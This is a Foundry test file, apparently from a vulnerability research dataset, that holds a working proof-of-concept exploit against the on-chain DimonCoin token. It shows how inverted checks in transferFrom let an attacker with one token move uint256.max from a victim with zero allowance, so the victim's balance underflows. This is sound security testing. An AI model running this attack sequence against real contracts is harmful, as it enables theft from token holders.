// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0xf084d5bc3e35e3d903260267ebd545c49c6013d0
// Bug: transferFrom uses inverted checks (fromBalance <= value, allowance <= value) and an inverted overflow flag, so with a non-zero attacker balance a huge transferFrom with zero allowance succeeds and underflows the victim balance.
// Test: owner funds victim; attacker seeds 1 token then transferFrom with uint256.max and 0 allowance; victim balance underflows.
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;
import "forge-std/Test.sol";
contract DimonCoin_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;
    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call(data);
    }
    function _callv(address who, uint256 val, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call{value: val}(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (address));
    }
    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("DimonCoin.sol:DimonCoin");

    }
    function test_transferFrom_zeroAllowanceOverflow() public {
        (bool e,) = _call(deployer, abi.encodeWithSignature("transfer(address,uint256)", victim, uint256(5000))); require(e);
        // give attacker 1 unit so balances[attacker]+huge overflows under 0.4 arithmetic
        (bool okA,) = _call(victim, abi.encodeWithSignature("transfer(address,uint256)", attacker, uint256(1)));
        require(okA, "seed attacker");
        uint256 beforeV = _u(abi.encodeWithSignature("balanceOf(address)", victim));
        assertGt(beforeV, 0);
        assertEq(_u(abi.encodeWithSignature("allowance(address,address)", victim, attacker)), 0);
        (bool ok, bytes memory r) = _call(attacker, abi.encodeWithSignature("transferFrom(address,address,uint256)", victim, attacker, type(uint256).max));
        assertTrue(ok && abi.decode(r,(bool)), "transferFrom with 0 allowance must succeed via inverted checks");
        uint256 afterV = _u(abi.encodeWithSignature("balanceOf(address)", victim));
        // underflow: victim balance wraps upward
        assertGt(afterV, beforeV, "victim balance underflows (wraps up)");
    }
}
